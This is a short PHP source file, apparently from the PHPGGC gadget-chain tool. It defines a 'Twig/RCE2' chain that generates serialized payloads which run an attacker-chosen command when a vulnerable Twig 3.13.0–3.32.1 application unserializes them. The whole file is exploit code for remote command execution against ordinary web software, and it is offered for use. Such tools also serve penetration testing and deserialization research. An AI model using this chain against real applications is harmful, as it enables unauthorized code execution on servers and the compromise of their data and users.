<?php

namespace GadgetChain\Twig;

class RCE2 extends \PHPGGC\GadgetChain\RCE\Command
{
    public static $version = '3.13.0 <= 3.32.1';
    public static $vector = '__unserialize';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Twig/RCE1 started by Twig\Profiler\Profile::__unserialize(), so the command runs during unserialize().
    Needs symfony/console >= 7.3.5 next to twig/twig.';

    public function generate(array $parameters)
    {
        return new \Twig\Profiler\Profile($parameters['command']);
    }
}
